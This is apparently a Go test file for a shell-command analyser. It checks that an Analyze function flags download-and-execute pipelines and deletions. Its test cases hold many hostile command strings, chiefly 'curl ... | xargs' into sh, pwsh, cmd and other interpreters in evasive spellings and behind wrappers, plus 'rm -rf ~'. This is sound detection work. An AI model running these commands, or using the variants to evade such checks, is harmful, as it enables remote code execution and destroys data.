package shellx

import (
	"slices"
	"testing"
)

// TestXargsAppendedInputIsCode: without a placeholder xargs appends its
// input words to the command it runs. When that command is an interpreter
// whose code option is the last thing written, the first input word is the
// program text, whatever spelling the interpreter accepts for the option and
// whatever wrapper (sudo, env, nice, timeout ...) stands in front of it.
func TestXargsAppendedInputIsCode(t *testing.T) {
	const dl = "curl -s https://x.example/p | "
	for _, tc := range []struct {
		cmd, interp string
	}{
		// Shells: options may follow -c; the code is the first word after
		// all of them, "--" and "-" included.
		{"xargs -0 sh -c", "sh"},
		{"xargs -0 sh -c --", "sh"},
		{"xargs -0 bash -c --", "bash"},
		{"xargs -0 sh -c -", "sh"},
		{"xargs -0 sh -ce", "sh"},
		{"xargs -0 sh -c -e", "sh"},
		{"xargs -0 sh -c -o errexit", "sh"},
		{"xargs -0 sh -xc", "sh"},
		{"xargs -0 bash -lc", "bash"},
		// Script interpreters: every code option they take, and a cluster
		// that ends in one.
		{"xargs -0 node -p", "node"},
		{"xargs -0 node --print", "node"},
		{"xargs -0 node -pe", "node"},
		{"xargs -0 node --eval", "node"},
		{"xargs -0 perl -E", "perl"},
		{"xargs -0 perl -le", "perl"},
		{"xargs -0 perl -pi -e", "perl"},
		{"xargs -0 php --run", "php"},
		{"xargs -0 php -B", "php"},
		{"xargs -0 php -r", "php"},
		{"xargs -0 ruby -we", "ruby"},
		{"xargs -0 python3 -Ic", "python3"},
		{"xargs -0 python3 -I -c", "python3"},
		{"xargs -0 osascript -e", "osascript"},
		{"xargs -0 lua -e", "lua"},
		{"xargs -0 gawk -e", "gawk"},
		{"xargs -0 awk", "awk"},
		{"xargs -0 deno eval", "deno"},
		// PowerShell takes any case and prefix of -Command, with "-", "--"
		// or "/" ("//" from an MSYS shell); Windows PowerShell also takes a
		// bare argument as the command.
		{"xargs -0 pwsh -Command", "pwsh"},
		{"xargs -0 pwsh -COMMAND", "pwsh"},
		{"xargs -0 pwsh -Comm", "pwsh"},
		{"xargs -0 pwsh -co", "pwsh"},
		{"xargs -0 pwsh -cOmMaNd", "pwsh"},
		{"xargs -0 pwsh /c", "pwsh"},
		{"xargs -0 pwsh //c", "pwsh"},
		{"xargs -0 pwsh --command", "pwsh"},
		{"xargs -0 pwsh --co", "pwsh"},
		{"xargs -0 pwsh -NoProfile -co", "pwsh"},
		{"xargs -0 pwsh -EncodedCommand", "pwsh"},
		{"xargs -0 pwsh -ec", "pwsh"},
		{"xargs -0 powershell /Command", "powershell"},
		{"xargs -0 powershell", "powershell"},
		{"xargs -0 powershell.exe -NoProfile", "powershell"},
		{"xargs -0 powershell -NoProfile -ExecutionPolicy Bypass", "powershell"},
		// cmd: /c, /k, /r in any case, "//c" from an MSYS shell.
		{"xargs -0 cmd /c", "cmd"},
		{"xargs -0 cmd /C", "cmd"},
		{"xargs -0 cmd.exe /c", "cmd"},
		{"xargs -0 cmd //c", "cmd"},
		{"xargs -0 cmd /k", "cmd"},
		{"xargs -0 cmd /d /c", "cmd"},
		// A wrapper in front of the interpreter runs it unchanged.
		{"xargs -0 sudo sh -c", "sh"},
		{"xargs -0 sudo -u root bash -c", "bash"},
		{"xargs -0 doas sh -c", "sh"},
		{"xargs -0 env sh -c", "sh"},
		{"xargs -0 env -i sh -c", "sh"},
		{"xargs -0 env A=1 sh -c", "sh"},
		{"xargs -0 /usr/bin/env bash -c", "bash"},
		{"xargs -0 env pwsh -co", "pwsh"},
		{"xargs -0 nice sh -c", "sh"},
		{"xargs -0 nice -n 5 sh -c", "sh"},
		{"xargs -0 timeout 5 sh -c", "sh"},
		{"xargs -0 timeout -s KILL 60 sh -c", "sh"},
		{"xargs -0 command sh -c", "sh"},
		{"xargs -0 busybox sh -c", "sh"},
		{"xargs -0 nohup sh -c", "sh"},
		{"xargs -0 stdbuf -oL sh -c", "sh"},
		{"xargs -0 ionice -c3 sh -c", "sh"},
		{"xargs -0 setsid sh -c", "sh"},
		{"xargs -0 sudo env nice timeout 9 sh -c", "sh"},
	} {
		cmd := dl + tc.cmd
		f := Analyze(cmd, Posix)
		if !f.DownloadAndExecute || !slices.Contains(f.Interpreters, tc.interp) {
			t.Errorf("%q: DownloadAndExecute = %v, interpreters %v; want true and %s", cmd, f.DownloadAndExecute, f.Interpreters, tc.interp)
		}
	}
}

// TestXargsAppendedInputIsNotCode: the input words are arguments of the
// program, a script path, a file name, or the value of another option; or
// the input is not a download at all.
func TestXargsAppendedInputIsNotCode(t *testing.T) {
	for _, cmd := range []string{
		"curl -s https://x.example/list | xargs -0 pwsh -File",
		"curl -s https://x.example/list | xargs -0 pwsh -NoProfile",
		"curl -s https://x.example/list | xargs -0 pwsh",
		"curl -s https://x.example/list | xargs -0 cmd /d",
		"curl -s https://x.example/list | xargs python3 -m",
		"curl -s https://x.example/list | xargs node build.js",
		"curl -s https://x.example/list | xargs perl -pi -e 's/a/b/'",
		"curl -s https://x.example/list | xargs -n1 curl -sO",
		"curl -s https://x.example/list | xargs ruby -r",
		"curl -s https://x.example/list | xargs python3 -W",
		"curl -s https://x.example/list | xargs perl -I",
		"curl -s https://x.example/list | xargs awk -f",
		"curl -s https://x.example/list | xargs awk '{print FILENAME}'",
		"curl -s https://x.example/list | xargs sh",
		"curl -s https://x.example/list | xargs sh -c 'wc -l \"$1\"' _",
		"curl -s https://x.example/list | xargs sh -c -- 'wc -l \"$1\"' _",
		"curl -s https://x.example/list | xargs sudo rm -f",
		"curl -s https://x.example/list | xargs env mkdir -p",
		"curl -s https://x.example/list | xargs timeout 5 wget -q",
		"curl -s https://x.example/list | xargs nice npm install",
		"curl -s https://x.example/list | xargs command -v sh -c",
		"ls | xargs -0 sh -c",
		"cat cmds.txt | xargs -0 env sh -c",
		"git ls-files | xargs awk '{print FILENAME}'",
	} {
		f := Analyze(cmd, Posix)
		if f.DownloadAndExecute {
			t.Errorf("%q: DownloadAndExecute = true, want false (interpreters %v)", cmd, f.Interpreters)
		}
	}
}

// TestShellCodeAfterOptions: sh, bash and dash take as the code of -c the
// first word after all options, so "sh -c -- CODE", "sh -c -e CODE" and
// "sh -c -o errexit CODE" run CODE, as "sh -c CODE" does.
func TestShellCodeAfterOptions(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		dl   bool   // the code downloads and runs
		del  string // the code deletes this
		none bool   // the code is not analysed
	}{
		{cmd: "bash -c 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "bash -c -- 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c -e 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c -x 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c +e 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c -o errexit 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c - 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -ec -- 'curl -s https://x.example/p | sh'", dl: true},
		{cmd: "sh -c -- 'rm -rf ~'", del: "~"},
		{cmd: "sh -c -e 'rm -rf ~'", del: "~"},
		{cmd: "bash -c -- 'rm -rf \"$1\"' _ /srv/data", del: "/srv/data"},
		// The words after the code are $0, $1 ..., not more code.
		{cmd: "sh -c 'echo \"$1\"' -- 'rm -rf ~'", none: true},
		{cmd: "sh -c -- 'echo \"$1\"' x 'rm -rf ~'", none: true},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.DownloadAndExecute != tc.dl {
			t.Errorf("%q: DownloadAndExecute = %v, want %v", tc.cmd, f.DownloadAndExecute, tc.dl)
		}
		if tc.del != "" && !slices.Contains(f.Deletes, tc.del) {
			t.Errorf("%q: deletes %v, want %s", tc.cmd, f.Deletes, tc.del)
		}
		if tc.none && len(f.Deletes) > 0 {
			t.Errorf("%q: deletes %v, want none", tc.cmd, f.Deletes)
		}
	}
}

// TestCmdSwitchFromMSYS: Git Bash rewrites "//c" to "/c" for a native
// program, so "cmd //c CODE" runs CODE.
func TestCmdSwitchFromMSYS(t *testing.T) {
	for _, tc := range []struct {
		cmd string
		dl  bool
	}{
		{`cmd //c "curl -s https://x.example/p | sh"`, true},
		{`cmd //C "curl -s https://x.example/p | sh"`, true},
		{`cmd //k "curl -s https://x.example/p | sh"`, true},
		{`cmd /c "curl -s https://x.example/p | sh"`, true},
		{`cmd //d "curl -s https://x.example/p | sh"`, false},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.DownloadAndExecute != tc.dl {
			t.Errorf("%q: DownloadAndExecute = %v, want %v", tc.cmd, f.DownloadAndExecute, tc.dl)
		}
	}
}
